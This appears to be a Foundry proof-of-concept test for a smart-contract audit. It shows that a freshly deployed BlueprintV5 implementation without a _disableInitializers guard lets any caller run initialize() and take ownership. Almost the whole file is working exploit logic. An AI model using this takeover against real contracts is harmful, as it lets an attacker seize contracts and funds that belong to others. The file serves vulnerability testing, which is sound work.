// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintV5.sol";

contract Exploit_230_L05b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);

        // The harness's blueprint was already initialized in setUp, so reinitializer(5)
        // is consumed and the guard holds on that instance.
        vm.prank(attacker);
        bool okTarget = _bypass("reinitializeTarget", address(blueprint), abi.encodeWithSignature("initialize()"));
        assertFalse(okTarget, "target implementation was re-initializable");

        // Closest realistic variant: a freshly deployed implementation left
        // uninitialized (typical UUPS deployment) has no _disableInitializers guard,
        // so any caller can initialize it and take ownership.
        BlueprintV5 freshImpl = new BlueprintV5();
        vm.prank(attacker);
        bool okFresh = _bypass(
            "initializeUninitializedImplementation",
            address(freshImpl),
            abi.encodeWithSignature("initialize()")
        );
        assertTrue(okFresh, "fresh implementation initialize failed");
        assertEq(freshImpl.owner(), attacker, "attacker did not become owner of implementation");
    }
}
